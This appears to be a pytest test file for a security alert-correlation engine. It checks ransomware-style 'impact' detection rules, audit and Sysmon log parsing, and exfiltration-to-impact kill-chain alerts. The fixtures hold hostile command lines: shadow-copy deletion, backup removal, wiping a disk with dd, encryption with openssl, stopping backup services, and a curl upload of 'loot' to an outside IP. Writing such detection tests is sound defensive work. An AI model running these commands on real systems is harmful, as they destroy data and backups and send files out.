import os
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlsplit, urlunsplit

import pytest
import pytest_asyncio
import redis.asyncio as redis

from app.engine.correlator import Correlator, TRACKED_KILL_CHAIN_TACTICS, load_rules
from app.engine.registry import RuleRegistry
from app.normalizer.decoders import decode_event

RULES_DIR = Path("/app/rules") if Path("/app/rules").is_dir() else Path(__file__).resolve().parents[2] / "rules"


@pytest_asyncio.fixture
async def redis_store():
    configured = os.getenv("TEST_REDIS_URL", os.getenv("REDIS_URL", "redis://localhost:6379/0"))
    parts = urlsplit(configured)
    client = redis.from_url(urlunsplit((parts.scheme, parts.netloc, "/12", parts.query, parts.fragment)), decode_responses=True)
    await client.flushdb()
    yield client
    await client.flushdb()
    await client.aclose()


def event(category="process", **fields):
    fields["event.category"] = category
    fields.setdefault("timestamp", datetime.now(timezone.utc).isoformat())
    return decode_event(fields)


@pytest.mark.asyncio
async def test_impact_rules_validate_and_hot_reload():
    registry = RuleRegistry(RULES_DIR)
    await registry.load_initial()
    rules = {rule.rule_id: rule for rule in registry.snapshot}
    assert {"8601", "8602", "8603", "8604"} <= rules.keys()
    assert all(rules[rule_id].mitre_tactic_id == "TA0040" for rule_id in ("8601", "8602", "8603", "8604"))
    assert TRACKED_KILL_CHAIN_TACTICS == (
        "reconnaissance",
        "initial_access",
        "execution",
        "persistence",
        "privilege_escalation",
        "defense_evasion",
        "credential_access",
        "discovery",
        "lateral_movement",
        "collection",
        "command_and_control",
        "exfiltration",
        "impact",
    )
    result = await registry.reload()
    assert not result["rejected"]
    assert registry.last_error is None


@pytest.mark.asyncio
async def test_recovery_encryption_wiping_and_shutdown_signatures(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    cases = [
        ("8601", event(process={"name": "vssadmin.exe", "command_line": "vssadmin.exe delete shadows /all /quiet"}), 15),
        ("8601", event(process={"name": "bcdedit.exe", "command_line": "bcdedit /set {default} recoveryenabled No"}), 15),
        ("8601", event(host={"os": "linux"}, process={"name": "rm", "command_line": "rm -rf /var/backups"}), 15),
        ("8602", event(process={"name": "openssl", "command_line": "openssl enc -aes-256-cbc -pass pass:secret /var/www/site/data"}), 15),
        ("8602", event("file", **{"file.path": "/tmp/README_FOR_DECRYPT.txt", "file.name": "README_FOR_DECRYPT.txt"}), 15),
        ("8602", event("file", **{"file.path": "/srv/database.sql.locked", "file.name": "database.sql.locked"}), 15),
        ("8602", decode_event('type=PATH msg=audit(1.0:9): item=0 name="/home/user/database.sql.locked" inode=123 auid=1000 comm="cat" exe="/usr/bin/cat"'), 15),
        ("8603", event(process={"name": "dd", "command_line": "dd if=/dev/zero of=/dev/sda bs=1M"}), 15),
        ("8603", event(process={"name": "cipher.exe", "command_line": r"cipher.exe /w:C:" + "\\"}), 15),
        ("8604", event(process={"name": "systemctl", "command_line": "systemctl stop postgresql"}), 11),
        ("8604", event(process={"name": "net.exe", "command_line": "net stop VeeamBackupSvc"}), 11),
        ("8604", event(process={"name": "shutdown.exe", "command_line": "shutdown.exe /s /f /t 0"}), 11),
    ]
    for rule_id, item, severity in cases:
        alert = next((alert for alert in await engine.evaluate(item) if alert.rule_id == rule_id), None)
        assert alert is not None, rule_id
        assert alert.severity == severity


@pytest.mark.asyncio
async def test_audit_and_sysmon_process_and_file_normalization():
    audit_exec = decode_event('type=EXECVE msg=audit(1.0:1): argc=3 a0="dd" a1="if=/dev/zero" a2="of=/dev/sda"')
    assert audit_exec.event_category == "process"
    assert audit_exec.process.name == "dd" and "of=/dev/sda" in audit_exec.process.command_line

    audit_path = decode_event('type=PATH msg=audit(1.0:2): item=0 name="/tmp/README_FOR_DECRYPT.txt" inode=123 auid=1000 comm="cat" exe="/usr/bin/cat"')
    assert audit_path.file.path == "/tmp/README_FOR_DECRYPT.txt"
    assert audit_path.file.name == "README_FOR_DECRYPT.txt"

    sysmon_process = decode_event({"EventID": "1", "Image": r"C:\Windows\System32\vssadmin.exe", "CommandLine": "vssadmin.exe delete shadows /all /quiet", "host": {"os": "windows", "name": "ws-1"}})
    assert sysmon_process.event_category == "process" and sysmon_process.process.name == "vssadmin.exe"
    sysmon_file = decode_event({"EventID": "11", "TargetFilename": r"C:\Users\Public\README_FOR_DECRYPT.txt", "host": {"os": "windows", "name": "ws-1"}})
    assert sysmon_file.event_category == "file" and sysmon_file.event_code == "11"
    assert sysmon_file.file.name == "README_FOR_DECRYPT.txt"


@pytest.mark.asyncio
async def test_exfiltration_then_impact_triggers_kill_chain(redis_store):
    engine = Correlator(redis_store, load_rules(RULES_DIR))
    exfil = event(host={"name": "impact-host"}, process={"name": "curl", "command_line": "curl -T /tmp/loot.tar.gz http://198.51.100.88:8080/upload"})
    impact = event(host={"name": "impact-host"}, process={"name": "vssadmin.exe", "command_line": "vssadmin.exe delete shadows /all /quiet"})
    assert any(alert.rule_id == "8501" for alert in await engine.evaluate(exfil))
    alerts = await engine.evaluate(impact)
    assert any(alert.rule_id == "8601" for alert in alerts)
    chain = next(alert for alert in alerts if alert.rule_id == "9001")
    assert chain.severity == 15
    assert {"8501", "8601"} <= set(chain.correlated_rule_ids)
